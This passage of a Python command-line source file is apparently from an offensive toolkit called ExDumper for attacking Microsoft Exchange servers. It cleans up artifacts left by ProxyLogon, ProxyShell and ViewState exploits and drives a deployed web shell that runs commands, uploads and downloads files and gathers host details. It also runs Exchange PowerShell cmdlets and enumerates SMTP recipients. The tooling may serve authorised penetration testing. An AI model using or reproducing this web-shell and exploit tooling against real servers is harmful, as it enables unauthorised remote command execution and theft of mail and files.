            plan.append({"artifact": "viewstate", "action": "delete the verification marker file"})
        if "shell" in selected:
            for key in ("proxylogon", "proxyshell"):
                state = workspace.state_get(key) or {}
                if state.get("shell_url") and key not in selected:
                    plan.append({"artifact": key, "action": "delete shell"})

        if app.ui.json_mode:
            if dry_run:
                _out(app, {"dry_run": True, "plan": plan})
                return
        elif dry_run:
            app.ui.table("Cleanup plan", ("Artifact", "Action"), [(p["artifact"], p["action"]) for p in plan])
            return

        results: dict[str, Any] = {}
        for name, cls in (
            ("proxylogon", ProxyLogonExploit),
            ("proxyshell", ProxyShellExploit),
            ("viewstate", ViewStateExploit),
        ):
            if name not in selected or not workspace.state_get(name):
                continue
            try:
                results[name] = cls(context).cleanup()
            except ExDumperError as exc:
                results[name] = {"error": str(exc)}
                app.ui.warn(f"{name} cleanup failed: {exc}")
        if "shell" in selected:
            shell_results = {}
            for key in ("proxylogon", "proxyshell"):
                state = workspace.state_get(key) or {}
                if state.get("shell_url") and key not in results:
                    shell = WebShell(session, state["shell_url"], param=state.get("param", "data"), ui=app.ui)
                    try:
                        shell_results[key] = shell.remove().ok
                    except ExDumperError:
                        shell_results[key] = False
            if shell_results:
                results["shell"] = shell_results

        if workspace:
            workspace.save_json("cleanup.json", results)
            workspace.record("cleanup", results=results)
        if app.ui.json_mode:
            _out(app, results)
            return
        rows = []
        for name, value in results.items():
            if isinstance(value, dict):
                for key, flag in value.items():
                    if isinstance(flag, bool):
                        rows.append((name, key, "ok" if flag else "failed"))
            else:
                rows.append((name, "result", str(value)))
        app.ui.table("Cleanup results", ("Artifact", "Step", "Status"), rows)
        if any("failed" in row for row in rows):
            app.ui.warn("some artifacts could not be removed; check the workspace cleanup.json")
        else:
            app.ui.good("cleanup complete")
    except ExDumperError as exc:
        _handle_error(app, exc)


# ---------------------------------------------------------------------------
# Web shell
# ---------------------------------------------------------------------------


@main.group("shell")
def shell_group():
    """Operate a deployed web shell."""


def _shell_from_state(app: AppContext, url: str | None) -> WebShell:
    target = app.require_target()
    if not url and app.workspace:
        for key in ("proxylogon", "proxyshell"):
            state = app.workspace.state_get(key) or {}
            if state.get("shell_url"):
                return WebShell(app.require_session(target), state["shell_url"], param=state.get("param", "data"), ui=app.ui)
    if not url:
        raise ConfigurationError("no shell URL (use --url or run an exploit first)")
    return WebShell(app.require_session(target), url, ui=app.ui)


@shell_group.command("exec")
@click.argument("command")
@click.option("--url", help="Shell URL")
@click.pass_context
def sh_exec(ctx, command, url):
    """Run a command through the shell."""
    app = _pass_ctx(ctx)
    try:
        shell = _shell_from_state(app, url)
        result = shell.exec(command, timeout=120)
        if app.ui.json_mode:
            _out(app, {"output": result.output, "error": result.error})
            return
        app.ui.raw(result.output or f"<no output> {result.error}")
    except ExDumperError as exc:
        _handle_error(app, exc)


@shell_group.command("info")
@click.option("--url", help="Shell URL")
@click.pass_context
def sh_info(ctx, url):
    """Collect host/user context from the shell."""
    app = _pass_ctx(ctx)
    try:
        shell = _shell_from_state(app, url)
        info = shell.info(timeout=120)
        if app.ui.json_mode:
            _out(app, info)
            return
        for key, value in info.items():
            app.ui.kv(key, truncate(value.replace("\n", " "), 140))
    except ExDumperError as exc:
        _handle_error(app, exc)


@shell_group.command("upload")
@click.argument("local", type=click.Path(exists=True))
@click.argument("remote")
@click.option("--url", help="Shell URL")
@click.pass_context
def sh_upload(ctx, local, remote, url):
    """Upload a local file to the server."""
    app = _pass_ctx(ctx)
    try:
        shell = _shell_from_state(app, url)
        result = shell.write_file(remote, Path(local).read_bytes())
        if result.error:
            raise ExDumperError(result.error)
        app.ui.good(f"uploaded {local} -> {remote}")
    except (ExDumperError, OSError) as exc:
        _handle_error(app, exc)


@shell_group.command("download")
@click.argument("remote")
@click.argument("local", type=click.Path())
@click.option("--url", help="Shell URL")
@click.pass_context
def sh_download(ctx, remote, local, url):
    """Download a file from the server."""
    app = _pass_ctx(ctx)
    try:
        shell = _shell_from_state(app, url)
        data = shell.read_bytes(remote)
        Path(local).write_bytes(data)
        app.ui.good(f"downloaded {remote} -> {local} ({human_size(len(data))})")
    except (ExDumperError, OSError) as exc:
        _handle_error(app, exc)


@shell_group.command("remove")
@click.option("--url", help="Shell URL")
@click.pass_context
def sh_remove(ctx, url):
    """Delete the shell from disk."""
    app = _pass_ctx(ctx)
    try:
        shell = _shell_from_state(app, url)
        result = shell.remove()
        if result.error:
            raise ExDumperError(result.error)
        app.ui.good("shell removed")
    except ExDumperError as exc:
        _handle_error(app, exc)


# ---------------------------------------------------------------------------
# PowerShell / SMTP / report
# ---------------------------------------------------------------------------


@main.command("ps")
@click.argument("cmdlet")
@click.argument("args", nargs=-1)
@click.pass_context
def cmd_ps(ctx, cmdlet, args):
    """Run an Exchange PowerShell cmdlet (e.g. ps Get-Mailbox -ResultSize 10)."""
    app = _pass_ctx(ctx)
    try:
        parsed = _parse_ps_args(list(args))
        ps = app.ps()
        try:
            result = ps.execute(cmdlet, parsed, timeout=180)
            if result.error:
                app.ui.error(result.error)
            if app.ui.json_mode:
                _out(app, {"output": result.output, "error": result.error})
                return
            app.ui.raw(result.output or "<no output>")
        finally:
            ps.close()
    except ExDumperError as exc:
        _handle_error(app, exc)


@main.group("smtp")
def smtp_group():
    """SMTP reconnaissance and relay testing."""


@smtp_group.command("info")
@click.option("--port", default=25, type=int)
@click.pass_context
def smtp_info(ctx, port):
    """Banner and EHLO extension discovery."""
    app = _pass_ctx(ctx)
    try:
        target = app.require_target()
        host, _ = target.smtp_host
        client = SmtpClient(host, port, ui=app.ui)
        banner = client.connect()
        extensions = client.ehlo()
        payload = {"banner": banner, "extensions": extensions}
        if app.workspace:
            app.workspace.save_json("smtp.json", payload)
        client.close()
        if app.ui.json_mode:
            _out(app, payload)
            return
        app.ui.kv("Banner", banner.splitlines()[0] if banner else "-")
        for name, value in extensions.items():
            app.ui.kv(name, value)
    except ExDumperError as exc:
        _handle_error(app, exc)


@smtp_group.command("enum")
@click.option("--users", "users_file", required=True)
@click.option("--port", default=25, type=int)
@click.pass_context
def smtp_enum(ctx, users_file, port):
    """Recipient enumeration through RCPT TO."""
    app = _pass_ctx(ctx)
    try:
        target = app.require_target()
        host, _ = target.smtp_host
        users = load_users(users_file)
        client = SmtpClient(host, port, ui=app.ui)
        client.connect()
        client.ehlo()
        results = client.probe_recipients(users)
        client.close()
        valid = [address for address, response in results.items() if response.code in (250, 251)]
        payload = {"tested": len(results), "valid": valid}
        if app.ui.json_mode:
            _out(app, payload)
            return
        app.ui.table("Recipients accepted", ("Address",), [(v,) for v in valid])
    except ExDumperError as exc:
        _handle_error(app, exc)


@smtp_group.command("relay-test")
@click.option("--from", "sender", default="test@example.com")
@click.option("--to", "recipient", default="relay-test@example.org")
@click.option("--port", default=25, type=int)
@click.pass_context
def smtp_relay(ctx, sender, recipient, port):
    """Test whether the receive connector relays externally."""
    app = _pass_ctx(ctx)
    try:
        target = app.require_target()
        host, _ = target.smtp_host
        client = SmtpClient(host, port, ui=app.ui)
        client.connect()
        client.ehlo()
        if app.credential:
            client.authenticate(app.credential)
        response = client.relay_test(sender, recipient)
        client.close()
        payload = {"code": response.code, "accepted": response.code in (250, 251), "detail": response.text}
        if app.ui.json_mode:
            _out(app, payload)
            return
        (app.ui.good if payload["accepted"] else app.ui.warn)(f"relay result: {response.code} {response.text[:120]}")
    except ExDumperError as exc:
        _handle_error(app, exc)


@main.command("report")
@click.option("-w", "--workspace", "workspace_path", type=click.Path(), help="Existing workspace directory")
@click.pass_context
def cmd_report(ctx, workspace_path):
    """Render an HTML/JSON report for a workspace."""
    app = _pass_ctx(ctx)
    try:
        candidate = workspace_path or app.output_dir
        if not candidate:
            raise ConfigurationError("pass the workspace with -w/--workspace (or -o)")
        report_path = write_report(_resolve_workspace(candidate))
        app.ui.good(f"report written to {report_path}")
    except ExDumperError as exc:
        _handle_error(app, exc)


def _parse_date(value: str | None) -> datetime | None:
    if not value:
        return None
    for fmt in ("%Y-%m-%d", "%Y-%m-%dT%H:%M:%S", "%Y-%m-%d %H:%M:%S"):
        try:
            return datetime.strptime(value, fmt).replace(tzinfo=timezone.utc)
        except ValueError:
            continue
    raise ConfigurationError(f"invalid date: {value!r} (expected YYYY-MM-DD)")


if __name__ == "__main__":  # pragma: no cover
    main()
